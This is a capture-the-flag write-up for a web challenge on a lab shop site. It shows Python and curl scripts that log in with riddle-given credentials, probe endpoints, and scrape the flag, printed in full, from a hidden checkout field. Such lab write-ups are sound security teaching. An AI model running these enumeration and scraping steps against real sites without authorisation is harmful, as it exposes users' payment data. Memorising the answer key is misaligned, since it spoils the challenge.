# The Shop (MCTF)

- **Category:** Web
- **Target:** `http://10.240.10.158`
- **Flag:** `MCTF26{S4f3_An0nym0us_p4yment}`

The riddle handed me a username and password — `mage` / `fireball` — so most of this was just logging in and reading what the site was willing to show an authenticated user. The flag ended up sitting in a hidden form field at checkout.

## Poking at the login

I started with plain `curl` to see what the front door and the login page looked like:

```bash
curl -sS -m 8 http://10.240.10.158/ | head -120
curl -sS -m 8 -i http://10.240.10.158/login | head -60
curl -sS -m 8 http://10.240.10.158/login | sed -n '/<main/,/<\/main>/p' | head -120
```

What came back was "The Gilded Cauldron" shop, and the login form just wanted `username` and `password`. The riddle hint was pretty on the nose: "mage was the name… fireball was the pass". So I logged in with a Python session:

```python
python3 - <<'PY'
import requests
s=requests.Session()
base='http://10.240.10.158'
r=s.post(f'{base}/login', data={'username':'mage','password':'fireball'}, allow_redirects=True)
print(r.status_code, r.url)
print('mage' in r.text.lower(), 'logout' in r.text.lower())
PY
```

```text
200 http://10.240.10.158/
True True
```

That told me I was in — the `mage` and `logout` strings were both there.

## Where I could go once logged in

Next I pulled the links off the homepage and then swept a handful of likely endpoints:

```python
python3 - <<'PY'
import requests,re
s=requests.Session(); base='http://10.240.10.158'
s.post(f'{base}/login', data={'username':'mage','password':'fireball'})
r=s.get(base+'/')
links=set(re.findall(r'href="([^"]+)"', r.text))
print(sorted(links))
PY
```

That turned up `/account`, `/cart`, `/orders`, `/potion/*`, `/logout`. Then the broader sweep:

```python
python3 - <<'PY'
import requests
s=requests.Session(); base='http://10.240.10.158'
s.post(f'{base}/login', data={'username':'mage','password':'fireball'})
for p in ['/account','/profile','/orders','/cart','/contact','/bard','/messages','/support','/inbox','/checkout','/pay','/payment','/api','/api/card','/api/account','/contact-bard','/message','/send']:
    r=s.get(base+p)
    print(p, r.status_code)
PY
```

The interesting ones: `/account` 200, `/orders` 200, `/cart` 200, `/checkout` 200.

## The masked sigil on my account

I went to `/account` and dumped the page:

```python
python3 - <<'PY'
import requests
s=requests.Session(); base='http://10.240.10.158'
s.post(f'{base}/login', data={'username':'mage','password':'fireball'})
r=s.get(base+'/account')
print(r.text)
PY
```

There was a saved payment method called "Enchanted Vault Sigil", issued by Royal Bank of Eldoria, with the sigil masked as `•••••••••••••••••••••••••ment}`. That trailing `ment}` was a bit of a giveaway that the masked value was the flag.

## Checkout gives it away

I added an item to the cart and went to checkout:

```python
python3 - <<'PY'
import requests
s=requests.Session(); base='http://10.240.10.158'
s.post(f'{base}/login', data={'username':'mage','password':'fireball'})
s.post(f'{base}/cart/add/health', data={'qty':'1'})
r=s.get(base+'/checkout')
print(r.status_code)
m=r.text[r.text.find('<main'):r.text.find('</main>')+7]
print(m[2800:6000])
PY
```

And there it was, sitting in the hidden `payment_method` input:

```html
<form method="post" action="/payment/pay">
  <input type="hidden" name="order_id" value="2">
  <input type="hidden" name="amount" value="25">
  <input type="hidden" name="sig" value="ff1ed8691ecfcdf7040243a253224bb4492bd88e4a9548f767151f2604a2345a">
  <input type="hidden" name="payment_method" value="MCTF26{S4f3_An0nym0us_p4yment}">
  <button class="btn wide">Continue to the Arcane Payment Gateway ❧</button>
</form>
```

## Pulling the flag out

Rather than eyeball it, I just scraped the field:

```python
python3 - <<'PY'
import requests, re
s=requests.Session(); base='http://10.240.10.158'
s.post(f'{base}/login', data={'username':'mage','password':'fireball'})
s.post(f'{base}/cart/add/health', data={'qty':'1'})
r=s.get(base+'/checkout')
print(re.search(r'name="payment_method" value="([^"]+)"', r.text).group(1))
PY
```

```text
MCTF26{S4f3_An0nym0us_p4yment}
```

## What I took from it

- The riddle credentials were the whole first step; without `mage` / `fireball` there's no account page to read.
- The UI masked the saved payment method, but the checkout form trusted the browser with the full value in a hidden input.
- A regex against `name="payment_method" value="..."` was all it took to get the flag.
